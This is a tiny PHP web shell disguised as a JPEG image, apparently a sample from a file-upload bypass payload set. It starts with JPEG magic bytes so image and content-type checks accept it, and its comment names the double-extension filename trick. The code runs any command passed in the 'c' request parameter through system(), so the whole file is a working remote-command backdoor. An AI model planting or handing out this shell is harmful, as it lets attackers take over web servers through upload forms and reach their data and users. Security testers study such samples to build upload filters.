����
<?php
/**
 * JPEG-PHP Polyglot
 * Filename: image.jpg.php or image.php
 * Technique: JPEG magic bytes (FF D8 FF E0) + PHP code
 * Bypass: Image validation + content-type checks
 * Risk: CRITICAL
 */

if(isset($_REQUEST['c'])){
    system($_REQUEST['c']);
}
?>
